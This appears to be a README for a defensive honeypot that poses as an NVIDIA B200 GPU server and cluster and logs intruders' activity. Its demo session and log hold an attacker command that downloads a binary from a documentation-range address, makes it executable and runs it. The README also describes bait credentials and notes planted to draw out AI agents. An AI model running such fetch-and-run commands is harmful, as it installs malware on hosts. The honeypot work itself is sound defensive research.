# honeypot

A server that is not there. It poses as a machine with eight of the most sought-after GPUs money can buy, and as the cluster round it, lets anybody in with the first password they try, and writes down what they do.

It is one Go program with no dependencies on the host. It speaks SSH, Telnet, HTTP, DNS and several dozen other protocols, from Ollama, Jupyter and the Kubernetes API to Redis, RDP and SIP. Behind them is one pretend machine, whose shell, files, processes and hardware agree with each other wherever you look, and behind that the others of its site. All of it is made up as it goes along, in memory: no attacker's command ever runs, and nothing is ever passed on.

```console
$ ssh root@203.0.113.10
root@203.0.113.10's password:
Welcome to NVIDIA DGX Server Version 7.6.0 (GNU/Linux 6.8.0-138-generic x86_64)
...
root@cn-29:~# uptime
 03:34:45 up 26 days, 18:16,  1 user,  load average: 12.94, 13.01, 13.00
root@cn-29:~# nvidia-smi
Sat Dec 26 03:34:46 2026
+-----------------------------------------------------------------------------------------+
| NVIDIA-SMI 580.178.04             Driver Version: 580.178.04     CUDA Version: 13.0     |
+-----------------------------------------+------------------------+----------------------+
| GPU  Name                 Persistence-M | Bus-Id          Disp.A | Volatile Uncorr. ECC |
| Fan  Temp   Perf          Pwr:Usage/Cap |           Memory-Usage | GPU-Util  Compute M. |
|                                         |                        |               MIG M. |
|=========================================+========================+======================|
|   0  NVIDIA B200                    On  |   00000000:1B:00.0 Off |                    0 |
| N/A   56C    P0            834W / 1000W |  159611MiB / 183359MiB |     91%      Default |
|                                         |                        |             Disabled |
+-----------------------------------------+------------------------+----------------------+
...
```

The files on it name other machines, a key opens them, and they are there:

```console
root@cn-29:~# ssh -i /home/infra/.ssh/id_ed25519 root@cn-31
...
root@cn-31:~# hostname; nvidia-smi --query-gpu=index,utilization.gpu,power.draw --format=csv | head -3
cn-31
index, utilization.gpu [%], power.draw [W]
0, 84 %, 846.95 W
1, 82 %, 854.21 W
root@cn-31:~# exit
...
root@cn-29:~# kubectl get nodes
NAME    STATUS   ROLES           AGE    VERSION
cn-29   Ready    worker          128d   v1.34.3
cn-30   Ready    worker          128d   v1.34.3
...
ctl01   Ready    control-plane   128d   v1.34.3
root@cn-29:~# cd /tmp && wget -t1 -T5 http://198.51.100.40/bins/x86_64 -O .x; chmod 777 .x; ./.x
--2026-12-26 03:34:52--  http://198.51.100.40/bins/x86_64
Connecting to 198.51.100.40:80... failed: Connection timed out.
Giving up.
```

And on the other side:

```console
$ sudo honeypot sessions ac91d2cbc0d6a8dc
Sessions opened from this one
...
The whole visit: honeypot sessions -visit ac91d2cbc0d6a8dc

12-26 03:34:44  198.51.100.7     ssh        conn.open      to port 22
...
12-26 03:34:44  198.51.100.7     ssh        login          root / hunter2  accepted
...
12-26 03:34:45  198.51.100.7     ssh        command        uptime
12-26 03:34:46  198.51.100.7     ssh        command        nvidia-smi
...
12-26 03:34:48  198.51.100.7     ssh        command        ssh -i /home/infra/.ssh/id_ed25519 root@cn-31
...
12-26 03:34:52  198.51.100.7     ssh        command        cd /tmp && wget -t1 -T5 hxxp://198.51.100.40/bins/x86_64 -O .x; chmod 777 .x; ./.x
12-26 03:34:57  198.51.100.7     ssh        file.download  root  hxxp://198.51.100.40/bins/x86_64  .x
...
```

## Quick start

To look round on your own machine, with nothing open to anybody else (this needs [Go](https://go.dev/dl/) 1.21 or later, which fetches the version it wants):

```sh
git clone https://github.com/The-IT-Dept/honeypot && cd honeypot
make run
ssh -p 2222 root@127.0.0.1      # in another window, with any password; it is the right one from then on
```

The dashboard is at <http://127.0.0.1:8099>. All of [these ports](deploy/try.yaml) have to be free, or it says which is not and stops: change that one in the file, or take its line out. [A visit to the cluster](docs/cluster.md#a-visit) shows what to try.

For the internet, take **a separate machine with nothing else on it**, and read [docs/install.md](docs/install.md) first: your own SSH has to move out of the way before port 22 is taken. There is no release yet, so build it yourself; releases will have archives for Linux, and this image under the same name.

With Docker, in the clone:

```sh
docker build -t ghcr.io/the-it-dept/honeypot:latest .
docker run -d --name honeypot --restart unless-stopped --read-only --cap-drop ALL --security-opt no-new-privileges --memory 1600m \
  -v honeypot-state:/var/lib/honeypot \
  -p 22:22 -p 80:80 -p 443:443 -p 8000:8000 -p 8888:8888 -p 11434:11434 \
  ghcr.io/the-it-dept/honeypot:latest
docker exec honeypot /honeypot report
```

That runs the example configuration, which knows no `public_ip` and shows the dashboard to nobody. [Give it a file of your own](docs/install.md#docker) for both.

With systemd, build on your own computer, and copy the program and its unit to the server:

```sh
GOOS=linux GOARCH=amd64 make build                  # or arm64
scp bin/honeypot deploy/honeypot.service you@server:
```

Then on the server:

```sh
sudo install -m 0755 honeypot /usr/local/bin/ && sudo mkdir -p /etc/honeypot
sudo honeypot init /etc/honeypot/honeypot.yaml      # then set public_ip and choose services
sudo honeypot check -config /etc/honeypot/honeypot.yaml
sudo install -m 0644 honeypot.service /etc/systemd/system/ && sudo systemctl enable --now honeypot
```

## What it pretends to be

What the network sees is what you list in the configuration:

| | Services |
| --- | --- |
| Getting in | SSH with SCP and SFTP, Telnet, ADB |
| Web and names | HTTP and HTTPS, with a few products of old releases that have known holes; authoritative DNS for domains of your own, and a fitting product behind each name in them: GitLab, webmail, a VPN |
| Models and tools | Ollama, vLLM, SGLang, LMDeploy, LiteLLM, Triton, Open WebUI, AnythingLLM, Jupyter, marimo, Ray, ComfyUI, Stable Diffusion web UI, Gradio, Langflow, Flowise, n8n, Kestra, Crawl4AI, OpenClaw, MLflow, Qdrant, Chroma, MCP and its Inspector, DCGM exporter |
| Clusters | Docker, a registry, GitLab, the Kubernetes API, kubelet, ingress-nginx, Argo Workflows, Argo CD, etcd, Consul, Nomad, Vault, MinIO, Portainer, Jenkins, Elasticsearch, Kibana, Prometheus, Grafana |
| Databases and files | Redis, MySQL, PostgreSQL, MongoDB, Memcached, ClickHouse, CouchDB, LDAP, ZooKeeper, rsync, FTP, TFTP |
| Windows | SMB, MSRPC with WMI, RDP, WinRM, SQL Server, VNC |
| Hardware | The server's management controller with its web page, Redfish and IPMI, the switch it hangs from, SNMP |
| Coins | An Ethereum node, Bitcoin Core, a Solana node, a Monero wallet and a miner |
| The rest | SMTP, POP3, IMAP, SOCKS and HTTP proxies, SIP, RTSP, MQTT, Modbus, S7, SSDP, WinBox, BGP, X11, IRC, Minecraft, Finger, Gopher, WHOIS, and one that takes whatever comes |

[docs/services.md](docs/services.md) has the names, ports and options.

Whoever gets in finds the site behind it, which needs no configuration:

| | What is there |
| --- | --- |
| Five more GPU nodes | SSH, the kubelet and the Slurm daemon, for jobs and pods that run on them |
| A bastion | SSH and a web proxy |
| A monitor | Prometheus, Alertmanager and Grafana |
| A head | The name server, the Kubernetes API and etcd, Slurm, MLflow, PostgreSQL |
| A file server | NFS and MinIO |
| A git server | GitLab, whose projects can be cloned and pushed to, and a registry |
| Two switches, and the management controllers of all these | Command lines, web pages and APIs. A machine can be turned off by its controller |

[docs/cluster.md](docs/cluster.md) has a map, a visit with the log of it, and where the pretence ends.

The credentials that lie about work too, but only against this program, never against the real service. Planted keys for AWS, Hugging Face, GitHub, OpenAI, Anthropic and others [open pretend accounts](docs/services.md#what-the-keys-on-the-machine-open). The bots, paste sites and mail servers that loot is sent to [answer as if it had arrived](docs/services.md#where-loot-goes). And notes in the files [ask automated assistants who they are](docs/services.md#notes-for-automated-assistants), which some answer.

## How it stays safe

- **No attacker's input reaches the host.** The shell is an interpreter inside the program, its files are in memory, and its commands are Go functions. The source has no way to start another program, and a test reads the source to make sure: `os/exec`, `unsafe` and plugins are forbidden everywhere, and real files and outgoing connections in all but a few named packages, none of which reads a visitor's protocol.
- **Nobody else is attacked through it.** Mail is accepted and kept. Tunnels, proxies, callbacks and calls to other companies' services are recorded, and refused or answered by a pretence. A datagram never gets an answer longer than itself until its sender has shown that the address is theirs, with two exceptions: DNS gives at most twice the length of the question, and IPMI at most 44 bytes more. Both are limited for each source.
- **It opens no connection of its own by default.** Three settings change that. `fetch` lets the pretend `wget` download a file so that you can study it: a plain GET, to a public address, at most 60 times an hour unless you say otherwise, and without a query, unless the address is that of a program and the query one random token. `acme` asks a certificate authority for certificates, and `notify` sends messages to an address of yours.
- **Everything has a limit:** connections, memory, time, output, files, logs. Disk use has a ceiling, and writing stops before the disk is full.
- **Attacker text is handled as hostile** to you as well, in the terminal and in the dashboard.
- **Each install is a different machine.** Names, serial numbers, keys and bait come from a secret seed.

What it is not:

- **It is not undetectable.** It emulates; it does not run the real thing. The source is public, and somebody who sits down to tell it from a real server will manage. It is made for bots, and for people in a hurry. A machine that is a GPU server, a telephone exchange and a Minecraft server at once gives itself away, so by default it opens five to nine ports that one careless owner might, and not the same ones on every install.
- **It is not a sandbox.** Malware is kept, not run, so you see what it is and not what it would have done next.
- **It is not proof against its own bugs.** That is why it goes on a machine where a break-in would gain nothing. [SECURITY.md](SECURITY.md) says how to report one.

## What you get

Events as JSON Lines, terminal recordings, and the files attackers leave, all under size limits; a dashboard on loopback, with Prometheus metrics, which begins with the story of the last day: who got in, how, and what they did and left; a message to a webhook when it matters, if you want one; and `honeypot report`, `sessions`, `replay` and `tail` for the command line. Dashboard and command line search everything that was kept, by address, command, path, prompt, password or hash.

They also say what is worth your time: what this sensor has never seen before, which sessions belong to one campaign by the keys, files, addresses and wallets they share, what each visitor was after over all the services it went through, and whether a script, a person or an AI agent was there, with the reasons. `honeypot export` writes a block list, STIX or Suricata rules, and with `-public` a list that you can hand to anybody; `honeypot trace` says who took a file of model weights that turns up somewhere. [docs/logs.md](docs/logs.md) describes all of it.

## Configuration

`honeypot init` writes [an example with every field explained](deploy/honeypot.example.yaml), with a few of the listeners of a GPU server turned on: which ones differs from seed to seed. `-profile` takes [groups of them](docs/install.md#which-ports), such as `windows`, `databases` or `industrial`, and `-profile everything` is for collectors. `profile: gpu-node` in the file, or `gpu-node-wide`, is one believable machine with its management controller, and needs no list. The fields to look at are `public_ip`, `listeners`, `zones` if you have a domain for it, and `admin`.

## The law, and other people's data

You are responsible for running this lawfully where you are. This is not legal advice.

- Run it only on machines and networks you own, or have written permission to monitor. It records what is sent to it and nothing else on the network; keep it that way.
- What it records can be about real people: IP addresses, passwords that belong to somebody whose account was stolen, files taken from somebody else. Treat all of it as personal information. Keep it no longer than you need, limit who can see it, and take passwords and addresses out of what you publish.
- In Australia, the Telecommunications (Interception and Access) Act 1979 is about communications on their way to somebody else, so recording what reaches your own server is on firmer ground than listening to a network. The Privacy Act 1988 may apply to what you keep, depending on who you are. Get advice if you run this for an organisation.
- Do not hack back. If somebody uploads material that is a crime to possess, stop, do not copy it, and call the police or, in Australia, the ACCCE.

## Contributing

[CONTRIBUTING.md](CONTRIBUTING.md) has seven rules that are not negotiable, and the layout of the source.

## Licence

Apache 2.0. See [LICENSE](LICENSE). Some data comes from the products that are posed as, for their looks to be right, and keeps its own licence: the Python library ([list](internal/cmds/core/py/lib/LICENCES.txt)), Open WebUI's icons (its licence is in the archive with them), WordPress's list of REST routes (GPL-2.0-or-later), the lines of Node.js that its traces show (MIT), the English words of BIP-39 (MIT), and Bitcoin Core's list of calls (MIT). Their names and marks belong to their owners, who have nothing to do with this.
